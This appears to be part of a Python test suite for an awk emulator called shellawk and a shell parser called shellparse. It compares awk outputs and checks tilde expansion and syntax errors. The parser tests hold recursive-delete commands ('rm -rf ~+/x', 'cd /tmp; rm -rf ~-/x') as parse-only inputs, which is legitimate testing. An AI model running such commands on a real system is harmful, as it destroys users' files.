        ("BEGIN{print 1/3, 100000*100000, 2^53, 0.1+0.2, -7%3, 7/2}", "", "0.333333 10000000000 9007199254740992 0.3 -1 3.5\n"),
        ("BEGIN{print length(\"hello\"), toupper(\"abc\"), tolower(\"ABC\"), index(\"abc\",\"c\"), int(-3.9)}", "", "5 ABC abc 3 -3\n"),
        ("function f(n){if(n<=1)return 1; return n*f(n-1)} BEGIN{print f(10)}", "", "3628800\n"),
        ("function g(a,i){a[i]=1} BEGIN{g(arr,\"k\"); for(k in arr) print k}", "", "k\n"),
        ("NR==2,NR==3 {print NR \": \" $0}", "a\nb\nc\nd\n", "2: b\n3: c\n"),
        ("/b/,/c/", "a\nb\nc\nd\n", "b\nc\n"),
        ("{ if ($1 > max) max = $1 } END { print max }", "5\n10\n9\n", "10\n"),
        ("{ print ($1 < $2) }", "10 9\nb a\n10 9x\n", "0\n0\n1\n"),
        ("{ print match($0, /b+/), RSTART, RLENGTH }", "abbbc\n", "2 2 3\n"),
        ("{ gsub(/[[:upper:][:digit:]]/, \"_\"); print }", "aB1c\n", "a__c\n"),
        ("{ gsub(/a{2}/, \"X\"); print }", "aaaa a aa\n", "XX a X\n"),
        ("BEGIN { print \"\\x41\\102\\103\", \"a\\qb\\.c\" }", "", "ABC aqb.c\n"),
        ("BEGIN { exit 3 } END { print \"end\" }", "", "end\n"),
        ("{ getline x; print $0 \"-\" x }", "1\n2\n3\n4\n", "1-2\n3-4\n"),
        ("BEGIN{s=\"aaa\"; gsub(/a/,\"b&b\",s); print s}", "", "babbabbab\n"),
        ("BEGIN{s=\"aaa\"; print gsub(/a/,\"\\\\&\",s), s}", "", "3 &&&\n"),
        ("{ print $(NF-1), $NF }", "a b c\n", "b c\n"),
    ]

    def test_outputs_match_real_awk(self):
        import shellawk
        for prog, data, out in self.EXPECTED:
            with self.subTest(prog=prog):
                res = shellawk.run(prog, None, {}, data, {})
                self.assertIsNotNone(res)
                self.assertEqual(res[0], out)

    def test_unsupported_input_falls_back(self):
        import shellawk
        self.assertIsNone(shellawk.run('BEGIN { while (("echo a" | getline l) > 0) print l }', None, {}, "", {}))


class Parser(unittest.TestCase):
    def test_tilde_plus_and_minus(self):
        for src in ("rm -rf ~+/x", "cd /tmp; rm -rf ~-/x"):
            with self.subTest(src=src):
                self.assertIn("tilde", repr(shellparse.parse(src)))

    def test_missing_separator_is_a_syntax_error(self):
        for src in ("echo a(b)", "echo a (b) c", "if true; then echo a fi x"):
            with self.subTest(src=src):
                self.assertIsNotNone(shellparse.parse(src)[1])
        self.assertIsNone(shellparse.parse("echo a; (echo b) | cat; { echo c; }")[1])


if __name__ == "__main__":
    unittest.main()
